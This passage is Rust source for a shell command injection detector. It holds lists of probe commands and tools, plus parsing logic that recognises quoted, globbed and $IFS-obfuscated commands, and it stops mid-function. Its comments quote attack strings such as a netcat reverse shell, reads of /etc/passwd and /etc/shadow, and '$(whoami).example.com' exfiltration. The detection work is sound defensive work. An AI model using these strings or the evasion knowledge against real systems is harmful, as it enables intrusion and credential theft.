//! Values that run a command where an application puts them into a shell's
//! line: `; cat /etc/passwd`, `| nc host 4444 -e /bin/sh`, `$(id)`.
//!
//! A word that is also a command is no finding: people write "cat", "find"
//! and "sort" all day, and `|` and `;` between words. What is looked for is
//! what a shell needs besides: a separator, then a program that is nothing
//! but a program (`wget`, `whoami`), or any program with what only a
//! command line has after it, a switch, a path, a redirect; a program
//! named by its path; and the few things that are written in no other
//! place, such as `/dev/tcp/` and `$IFS`.

/// What a probe runs first, to see whether anything is run at all.
const PROBES: [&[u8]; 22] = [
    b"id",
    b"pwd",
    b"ls",
    b"dir",
    b"cat",
    b"echo",
    b"sleep",
    b"ping",
    b"uname",
    b"whoami",
    b"ifconfig",
    b"ipconfig",
    b"hostname",
    b"env",
    b"ps",
    b"rm",
    b"sh",
    b"bash",
    b"nslookup",
    b"wget",
    b"curl",
    b"netstat",
];

/// Programs whose names are no words of anything else: one after a
/// separator is a command, whatever follows.
const TOOLS: [&[u8]; 27] = [
    b"busybox",
    b"ifconfig",
    b"ipconfig",
    b"whoami",
    b"uname",
    b"nslookup",
    b"netstat",
    b"wget",
    b"curl",
    b"chmod",
    b"chown",
    b"certutil",
    b"bitsadmin",
    b"tasklist",
    b"systeminfo",
    b"ncat",
    b"netcat",
    b"nohup",
    b"crontab",
    b"systemctl",
    b"gunzip",
    b"killall",
    b"traceroute",
    b"tracert",
    b"tftp",
    b"xxd",
    b"pwsh",
];

/// Programs whose names are words too, or what people write about
/// (`python`, `bash`): they count with what a command line has after them.
const WORDS: [&[u8]; 80] = [
    b"id",
    b"pwd",
    b"ls",
    b"dir",
    b"cat",
    b"echo",
    b"sleep",
    b"ping",
    b"hostname",
    b"type",
    b"find",
    b"sort",
    b"more",
    b"less",
    b"head",
    b"tail",
    b"cut",
    b"kill",
    b"touch",
    b"env",
    b"sh",
    b"rm",
    b"cp",
    b"mv",
    b"ps",
    b"awk",
    b"sed",
    b"grep",
    b"xargs",
    b"export",
    b"mount",
    b"tar",
    b"gzip",
    b"zip",
    b"tee",
    b"timeout",
    b"service",
    b"apt",
    b"yum",
    b"dpkg",
    b"rpm",
    b"pip",
    b"npm",
    b"gcc",
    b"java",
    b"cmd",
    b"net",
    b"wmic",
    b"reg",
    b"schtasks",
    b"ftp",
    b"uptime",
    b"arp",
    b"route",
    b"test",
    b"eval",
    b"exec",
    b"source",
    b"nc",
    b"dig",
    b"lua",
    b"node",
    b"ssh",
    b"scp",
    b"rsync",
    b"mkdir",
    b"unzip",
    b"bash",
    b"zsh",
    b"ksh",
    b"python",
    b"python2",
    b"python3",
    b"perl",
    b"php",
    b"ruby",
    b"powershell",
    b"telnet",
    b"base64",
    b"sudo",
];

/// Where programs are kept.
const BINS: [&[u8]; 5] = [
    b"/bin/",
    b"/usr/bin/",
    b"/sbin/",
    b"/usr/sbin/",
    b"/usr/local/bin/",
];

const SHELLS: [&[u8]; 6] = [b"sh", b"bash", b"zsh", b"ksh", b"dash", b"csh"];

/// What a program is run through, its name after their own: `busybox
/// wget`, `sudo cat /etc/shadow`, `env sh`.
const THROUGH: [&[u8]; 12] = [
    b"busybox", b"sudo", b"doas", b"exec", b"env", b"command", b"builtin", b"nohup", b"time",
    b"nice", b"setsid", b"timeout",
];

/// How much may stand before a backtick or a break of a line, for what
/// follows to count by what it is given: see `given`.
const WORD_BEFORE: usize = 40;

/// How many programs that another is run through are read in a row.
const THROUGH_MOST: usize = 4;

/// The longest name of a program that is read with quotes in it.
const QUOTED_NAME: usize = 16;

/// How much of what follows a separator is read for such a name: at every
/// separator of a long value it is read again.
const UNQUOTED_MOST: usize = 64;

/// A letter, a digit or `_`: what a program's name is made of.
fn in_name(byte: u8) -> bool {
    byte.is_ascii_lowercase() || byte.is_ascii_digit() || byte == b'_'
}

fn blanks(text: &[u8]) -> usize {
    (text.iter())
        .take_while(|byte| byte.is_ascii_whitespace())
        .count()
}

/// Blanks and tabs alone: where every break of a line is looked at for
/// itself, the ones after it are not read again for each.
fn spaces(text: &[u8]) -> usize {
    (text.iter())
        .take_while(|byte| matches!(byte, b' ' | b'\t'))
        .count()
}

/// Whether a command's name ends here: at the end, a blank, the next
/// separator, or the quote or bracket it was put in.
fn ends(rest: &[u8]) -> bool {
    rest.first().is_none_or(|byte| {
        byte.is_ascii_whitespace()
            || matches!(byte, b';' | b'|' | b'&' | b')' | b'`' | b'\'' | b'"')
    })
}

/// Whether a value, decoded and in lower case, would run a command in a
/// shell's line.
pub fn command(text: &[u8]) -> bool {
    for (i, byte) in text.iter().enumerate() {
        let rest = &text[i + 1..];
        let hit = match byte {
            b';' => runs(text, i, 1, Some(true)),
            // Also what a page of notes writes a command in: only as a
            // probe is one, or with its path.
            b'`' | b'\n' => runs(text, i, 1, None),
            b'|' => {
                let length = 1 + usize::from(rest.first() == Some(&b'|'));
                runs(text, i, length, Some(true)) || piped_to_a_shell(&text[i + length..])
            }
            // One `&` is between two parameters, and between two words.
            b'&' => {
                let double = rest.first() == Some(&b'&');
                runs(text, i, 1 + usize::from(double), Some(double))
            }
            b'$' => match rest {
                [b'(', b'(', sum @ ..] => reckoned(sum),
                [b'(', inside @ ..] => runs(text, i, 2, Some(true)) || substituted(inside),
                // `$IFS` stands for a blank where it ends there, before
                // what a command is given: in `$IFSabc` the shell reads
                // another name, and `$ifs?4d` is in a run of anything.
                _ => {
                    (rest.strip_prefix(b"{ifs"))
                        .is_some_and(|after| !after.first().is_some_and(|byte| in_name(*byte)))
                        || rest.strip_prefix(b"ifs").is_some_and(|after| {
                            after.first().is_none_or(|byte| {
                                byte.is_ascii_whitespace()
                                    || matches!(
                                        byte,
                                        b'/' | b'$'
                                            | b'-'
                                            | b'.'
                                            | b'~'
                                            | b'\''
                                            | b'"'
                                            | b';'
                                            | b'|'
                                    )
                            })
                        })
                }
            },
            b'/' => {
                let from = &text[i..];
                from.starts_with(b"/dev/tcp/")
                    || from.starts_with(b"/dev/udp/")
                    || rest.strip_prefix(b"bin/").is_some_and(|name| {
                        (SHELLS.iter()).any(|shell| name.strip_prefix(*shell).is_some_and(ends))
                    }) && rooted(&text[..i])
                    || switched(text, i, &[&b"cmd"[..], b"cmd.exe"])
                        && matches!(rest, [b'c' | b'k'] | [b'c' | b'k', b' ' | b'"' | b'\'', ..])
            }
            b'>' => rest
                .strip_prefix(b"&")
                .is_some_and(|to| to[blanks(to)..].starts_with(b"/dev/")),
            b'-' => {
                switched(text, i, &[&b"powershell"[..], b"powershell.exe"])
                    || switched(text, i, &[&b"sh"[..], b"bash"])
                        && matches!(rest, [b'c' | b'i'] | [b'c' | b'i', b' ' | b'"' | b'\'', ..])
                    || switched(text, i, &[&b"nc"[..], b"ncat", b"netcat"])
                        && (rest.iter())
                            .take_while(|byte| byte.is_ascii_lowercase())
                            .any(|byte| *byte == b'e')
            }
            _ => false,
        };
        if hit {
            return true;
        }
    }
    false
}

/// Whether a path that begins after `before` begins at the root, as one
/// given to a shell does: `/bin/sh`, `/usr/bin/sh`. In
/// `https://git.example/repo/tree/main/bin/sh` it is a file of a
/// repository, and `#!/bin/sh` is the first line of a script someone
/// shows.
fn rooted(before: &[u8]) -> bool {
    let before = (before.strip_suffix(b"/usr/local"))
        .or_else(|| before.strip_suffix(b"/usr"))
        .unwrap_or(before);
    let line = &before[..before.len()
        - before
            .iter()
            .rev()
            .take_while(|byte| **byte == b' ')
            .count()];
    !line.ends_with(b"#!")
        && !(before.last())
            .is_some_and(|byte| in_name(*byte) || matches!(byte, b'.' | b'-' | b'/' | b'~'))
}

/// Whether what follows a separator, which is `length` bytes at `at`, is a
/// command. `line` says whether the separator is one of a line's alone
/// (`;`, `|`, `&&`, `$(`): after the others, a backtick, a break of a line
/// or one `&`, only what is a command wherever it stands counts: a program
/// by its path, or a probe where the value begins.
fn runs(text: &[u8], at: usize, length: usize, line: Option<bool>) -> bool {
    // A probe is the whole value, or follows the quote or bracket that
    // the value was meant to close: `;id`, `');id`, `|id`.
    let leads = at <= 4
        && (text[..at].iter()).all(|byte| {
            byte.is_ascii_whitespace() || matches!(byte, b'\'' | b'"' | b')' | b']' | b'}')
        });
    let mut rest = &text[at + length..];
    rest = &rest[spaces(rest)..];
    // The line may go on after one break of it: `x;\ncat /etc/passwd`.
    // There a program counts by what it is given: `a;b;\ncurl;c;` is a
    // list with its sign at the end of each line.
    let mut broken = false;
    if let [b'\n', more @ ..] | [b'\r', b'\n', more @ ..] = rest {
        rest = &more[spaces(more)..];
        broken = true;
    }
    // `;{cat,/etc/passwd}`: bash makes a line of what the braces hold.
    let mut braced = false;
    if let [open @ (b'(' | b'{'), more @ ..] = rest {
        braced = *open == b'{';
        rest = &more[spaces(more)..];
    }
    if by_its_path(rest) || by_its_path_unquoted(rest) {
        return true;
    }
    // What a program needs to count after the separator, where it is not
    // one of a line's alone: see `given`.
    let here = |tool: bool, next: &[u8]| match line {
        Some(true) => true,
        Some(false) => tool || strong(next),
        None => given(text, at, next),
    };
    let (name, next) = rest.split_at(rest.iter().take_while(|byte| in_name(**byte)).count());
    // The name as the shell reads it, where quotes or a `\` are in it:
    // `w'g'et`, `w\get` and `"wget"` are `wget` to it. One that is in
    // quotes whole is a field of a list as well (`"";"id";"name"`): it
    // counts by what it is given alone.
    let mut plain = [0; QUOTED_NAME];
    if let Some((length, read, whole)) = unquoted(rest, &mut plain) {
        let (name, next) = (&plain[..length], &rest[read..]);
        let known = TOOLS.contains(&name) || WORDS.contains(&name);
        if !whole && leads && PROBES.contains(&name) && probed(next, text[at], false) {
            return true;
        }
        if known && argument(next, braced) && here(TOOLS.contains(&name), next) {
            return true;
        }
        if !whole && line == Some(true) && TOOLS.contains(&name) && ends(next) && !broken {
            return true;
        }
    }
    if name.is_empty() {
        return false;
    }
    // Where a row of a list of things sold begins: with the value, or
    // after the `,` that ends the row before.
    let row = text[at] == b';' && (at == 0 || text[at - 1] == b',');
    if leads && PROBES.contains(&name) && probed(next, text[at], row) {
        return true;
    }
    let tool = TOOLS.contains(&name);
    if line != Some(true) {
        return (tool || WORDS.contains(&name)) && argument(next, braced) && here(tool, next)
            || THROUGH.contains(&name)
                && here(line == Some(false), next)
                && through(name, next, braced);
    }
    // What it is run through says nothing of it: the program after it
    // counts as one after the separator does, and a shell alone too;
    // through several, and past their switches and a number (`sudo sudo`,
    // `nice -n 5`, `timeout 5`).
    if through(name, next, braced) {
        return true;
    }
    // `;wget`, `| curl x`: not `|php|` between two other words, nor
    // `(compatible; wget)`, which is what a `User-Agent` says.
    let alone = next.first().is_none_or(|byte| {
        byte.is_ascii_whitespace() || matches!(byte, b';' | b'`' | b'\'' | b'"')
    });
    tool && alone && !broken && !(row && listed(next))
        || (tool || WORDS.contains(&name)) && argument(next, braced)
        // The probe that waits: `x; sleep 5`.
        || name == b"sleep" && counted(next)
}

/// Whether `rest` begins with a program named by its path: `/bin/cat`,
/// `/usr/bin/id`; or by a pattern that the shell fills in with one, where
/// every directory fits one of `GLOBBED` and the last name a program:
/// `/bin/c?t`, `/???/??t`, `/b[i]n/ca*`. A run of anything has a `/`, a
/// `?` and a `[` in it soon enough, and fits none of them.
fn by_its_path(rest: &[u8]) -> bool {
    if let Some(name) = BINS.iter().find_map(|bin| rest.strip_prefix(*bin)) {
        let length = (name.iter())
            .take_while(|byte| in_name(**byte) || matches!(byte, b'.' | b'-'))
            .count();
        if length > 0 && ends(&name[length..]) {
            return true;
        }
    }
    let [b'/', path @ ..] = rest else {
        return false;
    };
    let length = (path.iter().take(GLOBBED_PATH + 1))
        .take_while(|byte| {
            in_name(**byte) || matches!(byte, b'/' | b'?' | b'*' | b'[' | b']' | b'!')
        })
        .count();
    if length > GLOBBED_PATH {
        return false;
    }
    let (path, end) = path.split_at(length);
    if !ends(end) || !path.iter().any(|byte| matches!(byte, b'?' | b'*' | b'[')) {
        return false;
    }
    let names: Vec<&[u8]> = path.split(|byte| *byte == b'/').collect();
    let Some((program, directories)) = names.split_last() else {
        return false;
    };
    // A name that is only `*` fits anything, and `/*/*` is a route.
    let fits = |pattern: &[u8], among: &[&[u8]]| {
        !pattern.is_empty()
            && !pattern.iter().all(|byte| *byte == b'*')
            && among.iter().any(|name| globbed(pattern, name))
    };
    !directories.is_empty()
        && directories
            .iter()
            .all(|directory| fits(directory, &GLOBBED))
        && [&PROBES[..], &TOOLS, &WORDS, &SHELLS]
            .iter()
            .any(|programs| fits(program, programs))
}

/// The directories that a program is named in by a pattern.
const GLOBBED: [&[u8]; 4] = [b"bin", b"sbin", b"usr", b"local"];

/// The longest path that is read as a pattern.
const GLOBBED_PATH: usize = 32;

/// Whether `name` fits `pattern` as the shell fits a file's name to one:
/// `?` is any one byte, `*` any run, `[...]` one of the bytes in it (or
/// none of them, after a `!` or a `^`). In time no more than the two
/// lengths multiplied: the last `*` is the one gone back to.
fn globbed(pattern: &[u8], name: &[u8]) -> bool {
    // The byte that the class or the byte at `at` stands for, and how
    // long it is written; none where it is a `*`.
    let one = |at: usize, byte: u8| -> Option<(bool, usize)> {
        match pattern[at] {
            b'*' => None,
            b'?' => Some((true, 1)),
            b'[' => {
                let negated = matches!(pattern.get(at + 1), Some(b'!' | b'^'));
                let from = at + 1 + usize::from(negated);
                match memchr::memchr(b']', pattern.get(from + 1..).unwrap_or_default()) {
                    Some(close) => {
                        let close = from + 1 + close;
                        let class = &pattern[from..close];
                        Some((class.contains(&byte) != negated, close + 1 - at))
                    }
                    None => Some((byte == b'[', 1)),
                }
            }
            literal => Some((literal == byte, 1)),
        }
    };
    let (mut p, mut n) = (0, 0);
    let mut star: Option<(usize, usize)> = None;
    while n < name.len() {
        if p < pattern.len() {
            match one(p, name[n]) {
                None => {
                    star = Some((p + 1, n));
                    p += 1;
                    continue;
                }
                Some((true, length)) => {
                    p += length;
                    n += 1;
                    continue;
                }
                Some((false, _)) => {}
            }
        }
        match star {
            Some((after, from)) => {
                p = after;
                n = from + 1;
                star = Some((after, from + 1));
            }
            None => return false,
        }
    }
    pattern[p..].iter().all(|byte| *byte == b'*')
}

/// How long a variable's name is, with what gives nothing if it is not set
/// after it (`x:-`, `x-`), where `inside` begins with them and a `}`.
fn expands_to_nothing(inside: &[u8]) -> Option<usize> {
    let name = (inside.iter().take(32))
        .take_while(|b| in_name(**b))
        .count();
    let after = &inside[name..];
    let default = match after {
        [b':', b'-', ..] => 2,
        [b'-', ..] => 1,
        _ => 0,
    };
    (name > 0 && after.get(default) == Some(&b'}')).then_some(name + default)
}

/// Whether `name` is one that a program is run through and a program
/// follows it, as one would after the separator, or a shell alone; through
/// several, and past their switches and a number (`sudo sudo`, `nice -n
/// 5`, `timeout 5`). No more of what follows is read than a few names and
/// their switches are long: at every separator of a long value it would be
/// read again.
fn through(name: &[u8], next: &[u8], braced: bool) -> bool {
    let (mut through_name, mut through_next) = (name, next);
    let mut read = 0;
    for _ in 0..THROUGH_MOST {
        if !THROUGH.contains(&through_name) {
            break;
        }
        let mut rest = through_next;
        loop {
            let blank = spaces(rest);
            if blank == 0 || read > THROUGH_READ {
                break;
            }
            rest = &rest[blank..];
            // A switch or a number ends where a word of the line does.
            let word = (rest.iter().take(THROUGH_READ))
                .take_while(|byte| {
                    !byte.is_ascii_whitespace() && !matches!(byte, b';' | b'|' | b'&' | b'`' | b')')
                })
                .count();
            let token = &rest[..word];
            let switch = token.len() > 1 && token[0] == b'-';
            let number = !token.is_empty() && token.iter().all(u8::is_ascii_digit);
            if !(switch || number) {
                break;
            }
            read += blank + word;
            rest = &rest[word..];
        }
        // More switches than anything honest gives it: they hide what
        // comes after them.
        if read > THROUGH_READ {
            return true;
        }
        if rest.len() == through_next.len() {
            break;
        }
        if by_its_path(rest) || by_its_path_unquoted(rest) {
            return true;
        }
        let (name, next) = rest.split_at(rest.iter().take_while(|b| in_name(**b)).count());
        if !name.is_empty()
            && (TOOLS.contains(&name) && ends(next)
                || SHELLS.contains(&name) && ends(next)
                || (TOOLS.contains(&name) || WORDS.contains(&name)) && argument(next, braced)
                || name == b"sleep" && counted(next))
        {
            return true;
        }
        read += rest.len() - next.len();
        (through_name, through_next) = (name, next);
    }
    false
}

/// How much of what follows names that a program is run through is read.
const THROUGH_READ: usize = 64;

/// Whether what follows one `&` is what only a command line has: a switch,
/// or a path in one of the system's directories. "Tips & more
/// http://example.com" and "Size & type /x" are a shop's words.
fn strong(next: &[u8]) -> bool {
    let rest = &next[blanks(next)..];
    matches!(rest, [b'-', letter, ..] if letter.is_ascii_lowercase())
        || address(rest)
        || [
            &b"/etc/"[..],
            b"/tmp/",
            b"/var/",
            b"/bin/",
            b"/sbin/",
            b"/usr/",
            b"/dev/",
            b"/proc/",
            b"/root/",
            b"/home/",
            b"~/",
        ]
        .iter()
        .any(|root| rest.starts_with(root))
}

/// Whether what stands before a backtick or a break of a line at `at` is
/// nothing, or what a command is given and no more: an address, the name
/// of a host or a file, a number, a switch (`127.0.0.1 -c 1`, `x.txt`);
/// and, at a backtick, whether the command ends as one does after the
/// backtick that closes it. A page of notes has words before the command
/// it shows ("Usage:", "Hello", "Thanks"), and words after its backticks.
fn given(text: &[u8], at: usize, next: &[u8]) -> bool {
    // Read no further back than that: at every separator of a long value
    // it would be read again.
    let before = &text[..at];
    let trailing = (before.iter().rev())
        .take(WORD_BEFORE + 1)
        .take_while(|b| b.is_ascii_whitespace())
        .count();
    let before = &before[..before.len() - trailing];
    if trailing > WORD_BEFORE || before.len() > WORD_BEFORE {
        return false;
    }
    let ended =
        text[at] != b'`' || memchr::memchr(b'`', next).is_none_or(|end| ticked(&next[end + 1..]));
    let mut words = before
        .split(|byte| byte.is_ascii_whitespace())
        .filter(|word| !word.is_empty());
    ended
        && words.clone().count() <= 4
        && words.all(|word| {
            word.iter()
                .all(|byte| in_name(*byte) || matches!(byte, b'.' | b'-' | b':'))
                && !word.ends_with(b".")
                && (word.iter().all(u8::is_ascii_digit)
                    || word.contains(&b'.')
                    || word[0] == b'-'
                    || word == b"localhost")
        })
}

/// `by_its_path` for a path with quotes or a `\` in it, which the shell
/// reads past: `/b'i'n/wget`.
fn by_its_path_unquoted(rest: &[u8]) -> bool {
    if rest.first() != Some(&b'/') {
        return false;
    }
    let length = (rest.iter().take(GLOBBED_PATH * 2))
        .take_while(|byte| {
            !byte.is_ascii_whitespace() && !matches!(byte, b';' | b'|' | b'&' | b')' | b'`')
        })
        .count();
    let path = &rest[..length];
    if !path.iter().any(|byte| matches!(byte, b'\'' | b'"' | b'\\')) {
        return false;
    }
    let mut plain: Vec<u8> = (path.iter())
        .filter(|byte| !matches!(byte, b'\'' | b'"' | b'\\'))
        .copied()
        .collect();
    plain.extend(rest.get(length).copied());
    by_its_path(&plain)
}

/// The name of a program that has quotes or a `\` in it, as the shell
/// reads it, into `plain`: how long it is, how much of `rest` it was, and
/// whether it was in one pair of quotes whole. None where it has neither,
/// is longer than `plain`, or a quote in it is not closed.
fn unquoted(rest: &[u8], plain: &mut [u8; QUOTED_NAME]) -> Option<(usize, usize, bool)> {
    let (mut length, mut read, mut pairs) = (0, 0, 0);
    let mut open = None;
    // Where the name was closed last, and how long it was by then: a
    // quote after it that nothing closes is the one the value reopens.
    let mut closed = (0, 0);
    while let Some(byte) = rest.get(read).filter(|_| read < UNQUOTED_MOST) {
        match byte {
            b'\'' | b'"' if open == Some(*byte) => {
                open = None;
                pairs += 1;
                closed = (length, read + 1);
            }
            b'\'' | b'"' if open.is_none() => open = Some(*byte),
            b'\\' if open.is_none() && rest.get(read + 1).is_some_and(|b| in_name(*b)) => {
                pairs += 2;
            }
            // What expands to nothing: `$@`, `$*`, `${x}`, `$()`, and two
            // backticks with nothing between them.
            b'$' | b'`' if open.is_none() => {
                let skip = match &rest[read..] {
                    [b'$', b'@' | b'*' | b'0'..=b'9', ..] | [b'`', b'`', ..] => 2,
                    [b'$', b'(', b')', ..] => 3,
                    [b'$', b'{', inside @ ..] if expands_to_nothing(inside).is_some() => {
                        expands_to_nothing(inside).unwrap_or_default() + 3
                    }
                    [b'$', b'{', inside @ ..] => {
                        match (inside.iter().take(33)).position(|b| *b == b'}') {
                            Some(end) if end > 0 && inside[..end].iter().all(|b| in_name(*b)) => {
                                end + 3
                            }
                            _ => break,
                        }
                    }
                    _ => break,
                };
                pairs += 1;
                read += skip;
                continue;
            }
            byte if in_name(*byte) => {
                *plain.get_mut(length)? = *byte;
                length += 1;
                if open.is_none() {
                    closed = (length, read + 1);
                }
            }
            _ => break,
        }
        read += 1;
    }
    let (length, read) = closed;
    let whole = pairs == 1 && matches!(rest.first(), Some(b'\'' | b'"')) && read >= 2 && {
        let quote = rest[0];
        rest[read - 1] == quote && !rest[1..read - 1].contains(&quote)
    };
    (pairs > 0 && length > 0).then_some((length, read, whole))
}

/// Whether what follows a name after a `;` goes on as a list of things
/// sold does, each with how many and for how much, and nothing where its
/// kind would stand: `;cat food 2kg;2;9.98,;curl cream;1;12.00`. The next
/// field is a number, or empty.
fn listed(rest: &[u8]) -> bool {
    memchr::memchr(b';', rest).is_some_and(|at| {
        let field = &rest[at + 1..];
        let digits = field
            .iter()
            .take_while(|byte| byte.is_ascii_digit())
            .count();
        match &field[digits..] {
            [b';', ..] => true,
            [] | [b',' | b'.', ..] => digits > 0,
            _ => false,
        }
    })
}

/// Whether what follows a probe's name, where the value begins with it, is
/// what follows a command: nothing, what it is given, the next command, or
/// the quote or bracket the value was meant to reopen. After a `|`, a
/// `|` and another name are a row of a table (`| id | name | price |`)
/// unless each is a probe, and after a break of a line a list of names is
/// one too; `` `ls` shows nothing `` is a sentence. `opener` is what the
/// probe was written after.
fn probed(next: &[u8], opener: u8, row: bool) -> bool {
    let listed = |rest: &[u8]| row && listed(rest);
    let line = opener == b'\n';
    let mut rest = next;
    loop {
        let given = rest;
        let blank = if line { spaces(rest) } else { blanks(rest) };
        rest = &rest[blank..];
        let more = match rest {
            [] => return true,
            [b'`', more @ ..] if opener == b'`' => return ticked(more),
            // A comment, or the next command whatever it is: no table
            // has these between its names.
            [b';', ..] => return !listed(rest),
            [b'#', ..] | [b'&', b'&', ..] | [b'|', b'|', ..] => return true,
            [b'|', ..] if opener != b'|' && !line => return true,
            [b'|' | b'&', more @ ..] => more,
            [b'\n' | b'\r', more @ ..] if line => more,
            // What it is given: in backticks, up to the one that closes,
            // and after a break of a line what a command is given.
            _ if blank > 0 => {
                return match opener {
                    b'`' => memchr::memchr(b'`', rest).is_none_or(|end| ticked(&rest[end + 1..])),
                    b'\n' => argument(given, false) || closed(rest),
                    _ => !listed(rest),
                };
            }
            [b')' | b'\'' | b'"' | b']' | b'}', ..] => return closed(rest),
            _ => return false,
        };
        let more = &more[blanks(more)..];
        if closed(more) {
            return true;
        }
        let name = more.iter().take_while(|byte| in_name(**byte)).count();
        if !PROBES.contains(&&more[..name]) {
            return false;
        }
        rest = &more[name..];
    }
}

/// Whether nothing is left but blanks and what closes or reopens a quote.
fn closed(rest: &[u8]) -> bool {
    (rest.iter()).all(|byte| {
        byte.is_ascii_whitespace() || matches!(byte, b'\'' | b'"' | b')' | b']' | b'}' | b'`')
    })
}

/// Whether what follows the backtick that closes a command is what follows
/// one there: nothing, the rest of the name of a host that the answer is
/// sent to (`` `whoami`.example.com ``), or the next command. `` `ls -la`
/// shows the hidden files `` is a sentence.
fn ticked(rest: &[u8]) -> bool {
    closed(rest)
        || matches!(rest, [b'.', next, ..] if next.is_ascii_alphanumeric())
        || matches!(
            rest[spaces(rest)..],
            [b';' | b'|' | b'#', ..] | [b'&', b'&', ..]
        )
}

/// Whether a number follows, and the command ends with it: `sleep 5`,
/// not "sleep 8 hours".
fn counted(next: &[u8]) -> bool {
    let blank = spaces(next);
    let rest = &next[blank..];
    let digits = rest.iter().take_while(|byte| byte.is_ascii_digit()).count();
    let end = &rest[digits..];
    blank > 0
        && digits > 0
        && (end[spaces(end)..].first()).is_none_or(|byte| {
            matches!(byte, b';' | b'|' | b'&' | b')' | b'#' | b'`' | b'\'' | b'"')
        })
}

/// Whether what follows a program's name is what a command line has
/// there: a switch, a path, a redirect, a variable, an address to fetch or
/// to connect to. `braced` says that the line is one of bash's braces,
/// where a comma stands for the blank.
fn argument(next: &[u8], braced: bool) -> bool {
    let after = match next {
        [b',', ..] if braced => 1,
        // `cat</etc/passwd` needs no blank.
        [b'<' | b'>', to @ ..] if path(to) => return true,
        _ => blanks(next),
    };
    if after == 0 {
        return false;
    }
    let rest = &next[after..];
    let dots = rest
        .iter()
        .take(2)
        .take_while(|byte| **byte == b'.')
        .count();
    match rest {
        [b'-', b'-', letter, ..] | [b'-', letter, ..] if letter.is_ascii_lowercase() => true,
        [b'<' | b'>', after @ ..] => redirected(after, false),
        [b'0'..=b'9', b'>', after @ ..] => redirected(after, true),
        [b'~', b'/', ..] => true,
        [b'$', next, ..] if matches!(next, b'(' | b'{' | b'_') || next.is_ascii_lowercase() => true,
        _ => {
            rest.starts_with(b"http://")
                || rest.starts_with(b"https://")
                || address(rest)
                || matches!(&rest[dots..], [b'/', next, ..]
                    if next.is_ascii_alphanumeric() || matches!(next, b'_' | b'.'))
        }
    }
}

/// Whether `rest` begins with an address as four numbers: `nc 10.0.0.1`.
fn address(rest: &[u8]) -> bool {
    let mut rest = rest;
    for part in 0..4 {
        let digits = rest.iter().take_while(|byte| byte.is_ascii_digit()).count();
        if !(1..=3).contains(&digits) {
            return false;
        }
        rest = &rest[digits..];
        if part < 3 {
            match rest {
                [b'.', more @ ..] => rest = more,
                _ => return false,
            }
        }
    }
    !rest
        .first()
        .is_some_and(|byte| in_name(*byte) || *byte == b'.')
}

/// Whether `rest` begins as a path does that is written out: `/etc/passwd`,
/// `./x.sh`, `~/.ssh/id_rsa`, `../x`, `${HOME}/x`. A run of anything
/// has a `/` and a letter in it soon enough: the first name is of two
/// letters and more, and ends as a name does.
fn path(rest: &[u8]) -> bool {
    let rest = match rest {
        [b'.', b'.', b'/', ..] | [b'$', b'{' | b'(', ..] => return true,
        [b'~', b'/', rest @ ..] | [b'.', b'/', rest @ ..] | [b'/', rest @ ..] => rest,
        _ => return false,
    };
    let name = (rest.iter())
        .take_while(|byte| in_name(**byte) || matches!(byte, b'.' | b'-'))
        .count();
    name >= 2
        && rest[name..].first().is_none_or(|byte| {
            byte.is_ascii_whitespace()
                || matches!(byte, b'/' | b';' | b'|' | b'&' | b')' | b'`' | b'\'' | b'"')
        })
}

/// Whether what follows a `<` or `>` is what a line redirects to: a path
/// (`>/tmp/x`, `> ./x`), another of its outputs (`>&2`), or the name of a
/// file that the command ends with (`>out`, `>>log`, `> out.txt`). "tops
/// &amp; more > outerwear" is a trail of a shop's pages: after a blank, a
/// name without a dot counts only where the sign had a number before it
/// (`2> err`), as `numbered` says.
fn redirected(after: &[u8], numbered: bool) -> bool {
    let after = after.strip_prefix(b">").unwrap_or(after);
    let blank = blanks(after);
    let rest = &after[blank..];
    if path(rest) || matches!(rest, [b'&', b'0'..=b'9' | b'-', ..]) {
        return true;
    }
    // After a blank, what begins as a path or a variable does.
    if blank > 0 && matches!(rest, [b'/' | b'~' | b'$', ..] | [b'.', b'/' | b'.', ..]) {
        return true;
    }
    let name = (rest.iter())
        .take_while(|byte| in_name(**byte) || matches!(byte, b'.' | b'-'))
        .count();
    let (name, end) = rest.split_at(name);
    let dotted = (name.windows(2)).any(|pair| pair[0] == b'.' && pair[1].is_ascii_alphanumeric());
    !name.is_empty()
        && (blank == 0 || numbered || dotted)
        && (end.iter())
            .find(|byte| !matches!(byte, b' ' | b'\t'))
            .is_none_or(|byte| matches!(byte, b';' | b'|' | b'&' | b')' | b'`'))
}

/// Whether the word before the `-` or `/` at `at`, with a blank between,
/// is one of `programs`, and a word of its own.
fn switched(text: &[u8], at: usize, programs: &[&[u8]]) -> bool {
    let before = &text[..at];
    let blank = (before.iter().rev())
        .take_while(|byte| **byte == b' ')
        .count();
    if blank == 0 {
        return false;
    }
    let before = &before[..before.len() - blank];
    programs.iter().any(|program| {
        before.strip_suffix(*program).is_some_and(|start| {
            !(start.last()).is_some_and(|byte| in_name(*byte) || matches!(byte, b'.' | b'-'))
        })
    })
}

/// `| sh`, `| bash` at the end: what was written before is run.
fn piped_to_a_shell(rest: &[u8]) -> bool {
    let rest = &rest[blanks(rest)..];
    SHELLS
        .iter()
        .any(|shell| (rest.strip_prefix(*shell)).is_some_and(|end| blanks(end) == end.len()))
}

/// How much of a command in `$(...)` is read for its end.
const SUBSTITUTED: usize = 80;

/// Whether `$(` holds a command: a probe or a program that is nothing
/// else, alone, or any program with what it is given. `$(this)`,
/// `$(document)` and `$(node).hide()` are jQuery's, and `$(id).val()` is
/// too.
fn substituted(inside: &[u8]) -> bool {
    let inside = &inside[blanks(inside)..];
    let (name, next) = inside.split_at(inside.iter().take_while(|byte| in_name(**byte)).count());
    let probe = PROBES.contains(&name) || TOOLS.contains(&name);
    if !probe && !WORDS.contains(&name) {
        return false;
    }
    let after = blanks(next);
    let rest = &next[after..];
    match rest {
        [b')', then @ ..] => probe && !called(then),
        _ => {
            after > 0
                && (rest.iter().take(SUBSTITUTED + 1))
                    .position(|byte| *byte == b')')
                    .is_some()
        }
    }
}

/// Whether what follows `$(name)` is what a script goes on with after a
/// call of jQuery's: `.hide()`, `[0]`, `.length`, `.style.display = x`.
/// `$(whoami).example.com` goes on as the name of a host, which the
/// answer is sent to.
fn called(then: &[u8]) -> bool {
    let mut rest = then;
    let mut labels = 0;
    while let [b'.', more @ ..] = rest {
        let label = (more.iter())
            .take_while(|byte| in_name(**byte) || **byte == b'-')
            .count();
        if label == 0 {
            break;
        }
        labels += 1;
        rest = &more[label..];
    }
    match rest {
        [b'(' | b'[', ..] => true,
        // With no name after it, it is in a name or a line of a shell's.
        _ if labels == 0 => false,
        // One name after it is a property; two and more, a host, where
        // the value ends with them or goes on as an address does.
